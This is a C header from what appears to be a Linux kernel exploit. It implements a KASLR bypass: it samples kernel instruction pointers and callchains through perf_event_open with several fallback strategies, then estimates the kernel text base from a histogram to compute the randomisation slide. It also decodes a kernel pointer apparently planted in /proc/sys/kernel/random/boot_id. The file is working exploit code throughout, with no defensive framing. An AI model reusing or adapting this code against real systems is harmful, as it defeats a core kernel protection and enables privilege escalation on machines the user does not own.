#ifndef GL_SLIDE_H
#define GL_SLIDE_H

#include <errno.h>
#include <fcntl.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <linux/perf_event.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/syscall.h>

#include "gl_arch.h"
#include "gl_log.h"

#ifndef __NR_perf_event_open
#if defined(__aarch64__)
#define __NR_perf_event_open 241
#else
#define __NR_perf_event_open 364
#endif
#endif

#define GL_SLIDE_BAD (~0ull)
#define GL_SLIDE_BUCKET_SHIFT 21u
#define GL_SLIDE_NUM_BUCKETS 4096u
#define GL_SLIDE_MAX_SAMPLES 500000u
#define GL_SLIDE_TEXT_LOW ((uint64_t)GL_KPTR_LOW)
#define GL_SLIDE_TEXT_HIGH ((uint64_t)GL_HEAP_LOW)

struct gl_perf_sample {
    struct perf_event_header h;
    uint64_t ip, pid_tid, time, addr, period;
    uint64_t cc[32];
};

static int gl_read_tracepoint_id(const char *name) {
    static const char *paths[] = {
        "/sys/kernel/tracing/events/syscalls/sys_enter_%s/id",
        "/sys/kernel/debug/tracing/events/syscalls/sys_enter_%s/id",
        0,
    };
    for (int i = 0; paths[i]; i++) {
        char fpath[256];
        snprintf(fpath, sizeof(fpath), paths[i], name);
        int fd = open(fpath, O_RDONLY);
        if (fd < 0)
            continue;
        char buf[32];
        int n = (int)read(fd, buf, sizeof(buf) - 1);
        close(fd);
        if (n > 0) {
            buf[n] = 0;
            int id = atoi(buf);
            if (id > 0)
                return id;
        }
    }
    return 0;
}

static inline int gl_is_kernel_text_ptr(uint64_t v, uint64_t base) {
    return v >= base && v < GL_KPTR_HIGH;
}

static int gl_perf_open_sampler(const char **strategy) {
    struct perf_event_attr a;
    int tp = gl_read_tracepoint_id("getpid");
    if (!tp)
        tp = gl_read_tracepoint_id("gettid");
    if (!tp)
        tp = gl_read_tracepoint_id("getuid");

    memset(&a, 0, sizeof(a));
    a.size = sizeof(a);
    a.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_CALLCHAIN | PERF_SAMPLE_TID;
    a.sample_max_stack = 24;
    a.disabled = 1;
    a.exclude_hv = 1;
    a.exclude_kernel = 0;
    a.exclude_user = 0;

    if (tp > 0) {
        a.type = PERF_TYPE_TRACEPOINT;
        a.config = (uint64_t)tp;
        a.sample_period = 1;
        *strategy = "tracepoint";
        int fd = (int)syscall(__NR_perf_event_open, &a, 0, -1, -1, 0ul);
        if (fd >= 0)
            return fd;
    }

    memset(&a, 0, sizeof(a));
    a.size = sizeof(a);
    a.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_CALLCHAIN | PERF_SAMPLE_TID;
    a.sample_max_stack = 24;
    a.disabled = 1;
    a.exclude_hv = 1;
    a.type = PERF_TYPE_HARDWARE;
    a.config = PERF_COUNT_HW_CPU_CYCLES;
    a.sample_period = 50000;
    a.exclude_user = 1;
    *strategy = "hw_cpu_cycles";
    int fd = (int)syscall(__NR_perf_event_open, &a, 0, -1, -1, 0ul);
    if (fd >= 0)
        return fd;

    memset(&a, 0, sizeof(a));
    a.size = sizeof(a);
    a.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_CALLCHAIN | PERF_SAMPLE_TID;
    a.sample_max_stack = 24;
    a.disabled = 1;
    a.exclude_hv = 1;
    a.type = PERF_TYPE_SOFTWARE;
    a.config = PERF_COUNT_SW_PAGE_FAULTS;
    a.sample_period = 1;
    *strategy = "sw_page_faults";
    fd = (int)syscall(__NR_perf_event_open, &a, 0, -1, -1, 0ul);
    if (fd >= 0)
        return fd;

    memset(&a, 0, sizeof(a));
    a.size = sizeof(a);
    a.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_CALLCHAIN | PERF_SAMPLE_TID;
    a.sample_max_stack = 24;
    a.disabled = 1;
    a.exclude_hv = 1;
    a.type = PERF_TYPE_SOFTWARE;
    a.config = PERF_COUNT_SW_CPU_CLOCK;
    a.sample_period = 100000;
    *strategy = "sw_cpu_clock";
    return (int)syscall(__NR_perf_event_open, &a, 0, -1, -1, 0ul);
}

static uint64_t gl_perf_leak_text_start(uint64_t base) {
    const char *strategy = "none";
    int fd = gl_perf_open_sampler(&strategy);
    if (fd < 0) {
        info("perf leak refused, errno %d, paranoid gate blocks kernel sampling", errno);
        return 0;
    }

    long pg = sysconf(_SC_PAGESIZE);
    size_t sz = (size_t)pg * 33u;
    void *b = mmap(0, sz, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
    if (b == MAP_FAILED) {
        close(fd);
        return 0;
    }
    ioctl(fd, PERF_EVENT_IOC_RESET, 0);
    ioctl(fd, PERF_EVENT_IOC_ENABLE, 0);
    volatile int x = 0;
    for (int i = 0; i < 3000000; i++) {
        syscall(__NR_gettid);
        getpid();
        x += i;
    }
    ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);
    (void)x;

    struct perf_event_mmap_page *h = b;
    uint64_t hd = h->data_head, tl = 0;
    char *d = (char *)b + h->data_offset;
    uint64_t ds = h->data_size;
    if (hd == 0) {
        munmap(b, sz);
        close(fd);
        return 0;
    }

    uint64_t *kaddrs = malloc((size_t)GL_SLIDE_MAX_SAMPLES * sizeof(uint64_t));
    if (!kaddrs) {
        munmap(b, sz);
        close(fd);
        return 0;
    }
    unsigned kcount = 0;
    while (tl < hd && kcount < GL_SLIDE_MAX_SAMPLES) {
        struct gl_perf_sample *s = (struct gl_perf_sample *)(d + (tl % ds));
        if (s->h.size == 0)
            break;
        tl += s->h.size;
        uint64_t all[33];
        int ac = 1;
        all[0] = s->ip;
        for (int c = 0; c < 24 && s->cc[c]; c++)
            all[ac++] = s->cc[c];
        for (int i = 0; i < ac && kcount < GL_SLIDE_MAX_SAMPLES; i++)
            if (gl_is_kernel_text_ptr(all[i], base))
                kaddrs[kcount++] = all[i];
    }
    if (kcount == 0) {
        free(kaddrs);
        munmap(b, sz);
        close(fd);
        return 0;
    }

    uint64_t kmin = ~0ull;
    for (unsigned i = 0; i < kcount; i++)
        if (kaddrs[i] < kmin)
            kmin = kaddrs[i];

    unsigned *hist = calloc(GL_SLIDE_NUM_BUCKETS, sizeof(unsigned));
    if (!hist) {
        free(kaddrs);
        munmap(b, sz);
        close(fd);
        return 0;
    }
    uint64_t base_addr = kmin & ~(((uint64_t)1 << GL_SLIDE_BUCKET_SHIFT) - 1);
    for (unsigned i = 0; i < kcount; i++) {
        uint64_t off = (kaddrs[i] - base_addr) >> GL_SLIDE_BUCKET_SHIFT;
        if (off < GL_SLIDE_NUM_BUCKETS)
            hist[off]++;
    }
    unsigned max_hits = 0;
    for (unsigned i = 0; i < GL_SLIDE_NUM_BUCKETS; i++)
        if (hist[i] > max_hits)
            max_hits = hist[i];
    unsigned threshold = max_hits / 10u;
    int first_bucket = -1;
    for (unsigned i = 0; i < GL_SLIDE_NUM_BUCKETS; i++)
        if (hist[i] > threshold) {
            first_bucket = (int)i;
            break;
        }
    uint64_t text_start = first_bucket < 0
                              ? base_addr
                              : base_addr + ((uint64_t)first_bucket << GL_SLIDE_BUCKET_SHIFT);
    info("perf leak strategy %s, %u ktext ptrs, text_start 0x%llx", strategy, kcount,
         (unsigned long long)text_start);
    free(hist);
    free(kaddrs);
    munmap(b, sz);
    close(fd);
    return text_start;
}

static uint64_t gl_leak_kaslr_slide(uint64_t link_base) {
    uint64_t text_start = gl_perf_leak_text_start(link_base);
    if (!gl_is_kernel_text_ptr(text_start, link_base))
        return GL_SLIDE_BAD;
    uint64_t align = ((uint64_t)1 << GL_SLIDE_BUCKET_SHIFT) - 1;
    uint64_t runtime_base = (text_start & ~align) + (link_base & align);
    return runtime_base - link_base;
}

static inline uint64_t gl_dmap_alias(uint64_t page_offset, uint64_t image_base,
                                     uint64_t phys_offset, uint64_t phys_load,
                                     uint64_t link_addr) {
    return page_offset + (link_addr - image_base) + (phys_load - phys_offset);
}

static int gl_hexval(int c) {
    if (c >= '0' && c <= '9')
        return c - '0';
    if (c >= 'a' && c <= 'f')
        return c - 'a' + 10;
    if (c >= 'A' && c <= 'F')
        return c - 'A' + 10;
    return -1;
}

static uint64_t gl_bootid_read_slide(uint64_t anchor_link) {
    int fd = open("/proc/sys/kernel/random/boot_id", O_RDONLY);
    if (fd < 0)
        return GL_SLIDE_BAD;
    char buf[64];
    ssize_t n = read(fd, buf, sizeof(buf) - 1);
    close(fd);
    if (n <= 0)
        return GL_SLIDE_BAD;
    unsigned char raw[16];
    int out = 0, nibble = -1;
    for (ssize_t i = 0; i < n && out < 16; i++) {
        int v = gl_hexval((unsigned char)buf[i]);
        if (v < 0)
            continue;
        if (nibble < 0) {
            nibble = v;
            continue;
        }
        raw[out++] = (unsigned char)((nibble << 4) | v);
        nibble = -1;
    }
    if (out != 16)
        return GL_SLIDE_BAD;
    uint64_t leaked = 0;
    for (int i = 0; i < 8; i++)
        leaked |= (uint64_t)raw[i] << (i * 8);
    if (leaked < GL_SLIDE_TEXT_LOW || leaked >= GL_KPTR_HIGH)
        return GL_SLIDE_BAD;
    uint64_t slide = leaked - anchor_link;
    if ((slide & 0xffffull) != 0)
        return GL_SLIDE_BAD;
    int64_t signed_slide = (int64_t)slide;
    if (signed_slide > 0x40000000 || signed_slide < -0x40000000)
        return GL_SLIDE_BAD;
    return slide;
}

#endif
